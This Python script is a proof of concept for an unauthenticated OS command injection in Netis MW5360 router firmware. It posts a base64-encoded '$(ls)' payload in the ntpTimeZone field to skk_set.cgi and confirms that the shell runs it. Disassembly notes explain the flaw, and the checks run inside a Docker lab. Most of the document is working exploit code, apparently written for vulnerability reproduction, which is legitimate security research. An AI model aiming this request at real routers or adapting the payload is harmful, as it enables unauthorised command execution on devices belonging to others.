#!/usr/bin/env python3
"""VULN-mw5360-80 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field ntpTimeZone, executed by cscripts time.sh (CWE-78).

Vendor /bin/script/*.sh are symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  Invoked as time.sh it runs call_time (0x412ea0):

    apmib_get(0x16f, &ntpEnabled)     ; 0x412f08  (ntpEnabled)
    apmib_get(0x170, tz_buf)          ; 0x412f1c  (ntpTimeZone, 8-byte string)
    apmib_get(0x171, srv_buf)         ; 0x412f30  (ntpServIp)
    ...
    p = strchr(tz_buf, ' ')           ; 0x412f44
    if (p) {                          ; 0x412f54
        *p = 0;                       ; 0x412f60  (truncate at first space)
        RunSystemCmd("echo \"UTC%s\" >/etc/TZ", ..., tz_buf);  ; 0x412f88
    }

The TZ value is pasted inside a double-quoted string that is handed to
/bin/sh by RunSystemCmd (system()).  A command substitution such as $(ls)
is evaluated by the shell BEFORE echo runs, so its output lands in /etc/TZ
(a symlink to /var/TZ).  ntpTimeZone is a type-0x10 (base64) 8-byte MIB
field, so the usable payload is at most 7 characters; no spaces are allowed
before the terminating space because of the strchr() truncation above.

The setter is the unauthenticated skk_set.cgi loop_set write; the skk_set
table entry `time_set` calls time_call (0x41493c) which runs
RunSystemCmd("/bin/script/time.sh") right after a successful write.

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/time.sh cannot be
executed by /bin/sh (its e_ident[8] is 1 while qemu-mipsel binfmt magic
requires 0), so the RunSystemCmd call triggered by time_set fails with an
exec-format error.  The PoC therefore invokes the very same vendor script
directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 15 \
        /qemu-mipsel-static /bin/script/time.sh

which is the same call the vendor time_call (0x41493c) makes via
RunSystemCmd("/bin/script/time.sh").

Checks (all must hold for PASS):
  1. baseline recorded: /var/TZ content before any change;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign ntpTimeZone=base64("UTC+8 x") -> skk_set SUCCESS and
     time.sh writes exactly "UTCUTC+8\n" to /var/TZ (normal echo, no execution);
  4. control: payload base64("$(ls) a") stored via skk_set but time.sh not run
     -> /var/TZ unchanged (still "UTCUTC+8\n");
  4b. skk_get app=time reflects ntpTimeZone == the posted base64 (proves the
     field really is MIB oid 0x170);
  5. trigger: run time.sh -> /var/TZ starts with "UTC" and now contains the
     directory listing produced by $(ls) (contains "etc" and "web" lines).

Usage:
    python3 poc/vuln-mw5360-80-cmdinj-ntptimezone.py --target http://127.0.0.1:56538
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-80-cmdinj-ntptimezone.py --target 127.0.0.1 --port 56538
"""
import argparse
import base64
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TIME_GET = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=time"
SET_PATH = "/cgi-bin/skk_set.cgi"
TZ_FILE = "/var/TZ"
SCRIPT = "/bin/script/time.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload_for():
    """7 bytes max for the 8-byte ntpTimeZone MIB field: $(ls) + space + 1."""
    return "$(ls) a"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_time_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "15",
                            QEMU, SCRIPT], capture_output=True, timeout=45)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def read_tz(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % TZ_FILE)
    return out


def post_timezone(base, tz_value, servip="1.1.1.1"):
    body = urllib.parse.urlencode({"time_set": "1", "ntpEnabled": "1",
                                   "ntpTimeZone": tz_value,
                                   "ntpServIp": servip}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline (record only)
    before = read_tz(container)
    print("[INFO] /var/TZ before: %r" % before[:120].replace("\n", "\\n"))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign timezone with space -> normal echo, exactly UTCUTC+8
    benign = base64.b64encode(b"UTC+8 x").decode()
    st, body = post_timezone(base, benign)
    rc, sout = run_time_sh(container)
    out = read_tz(container)
    checks.add("control: benign ntpTimeZone=base64('UTC+8 x') -> SUCCESS, /var/TZ == 'UTCUTC+8\\n'",
               st == 200 and "SUCCESS" in body and out == "UTCUTC+8\n",
               "HTTP %d body=%r TZ=%r" % (st, body.strip()[:40], out[:60]))

    # 4) control: payload stored but time.sh not run yet
    pl = payload_for()
    b64pl = base64.b64encode(pl.encode()).decode()
    st, body = post_timezone(base, b64pl)
    out = read_tz(container)
    checks.add("control: payload stored but time.sh not run -> /var/TZ unchanged",
               st == 200 and "SUCCESS" in body and out == "UTCUTC+8\n",
               "HTTP %d body=%r TZ=%r" % (st, body.strip()[:40], out[:60]))

    # 4b) skk_get reflects ntpTimeZone (proves the field is oid 0x170)
    st, body = http_request(base + TIME_GET)
    checks.add("ntpTimeZone in MIB equals the posted base64 (skk_get app=time)",
               ('"ntpTimeZone":"' + b64pl + '"') in body,
               "HTTP %d b64=%s" % (st, b64pl))

    # 5) trigger: run time.sh -> echo "UTC$(ls)" >/etc/TZ
    rc, sout = run_time_sh(container)
    out = read_tz(container)
    print("time.sh output tail: %r" % sout[-200:])
    lines = [x for x in out.splitlines() if x.strip()]
    ok_listing = (out.startswith("UTC") and "etc" in lines and "web" in lines and out != "UTCUTC+8\n")
    checks.add("trigger: time.sh ran $(ls) inside echo \"UTC%s\" -> /var/TZ holds the listing",
               ok_listing, "TZ first lines=%r" % (lines[:6],))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s time_set=1&ntpEnabled=1&ntpTimeZone=base64('$(ls) a') wrote MIB oid 0x170 (8-byte string); "
          "cscripts time.sh call_time 0x412ea0 ran echo \"UTC$(ls)\" >/etc/TZ (0x412f88): /var/TZ now starts with 'UTC' "
          "and contains the directory listing; benign 'UTC+8 x' control wrote exactly 'UTCUTC+8'; no-trigger control "
          "left /var/TZ unchanged; login_flag=0" % SET_PATH)
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
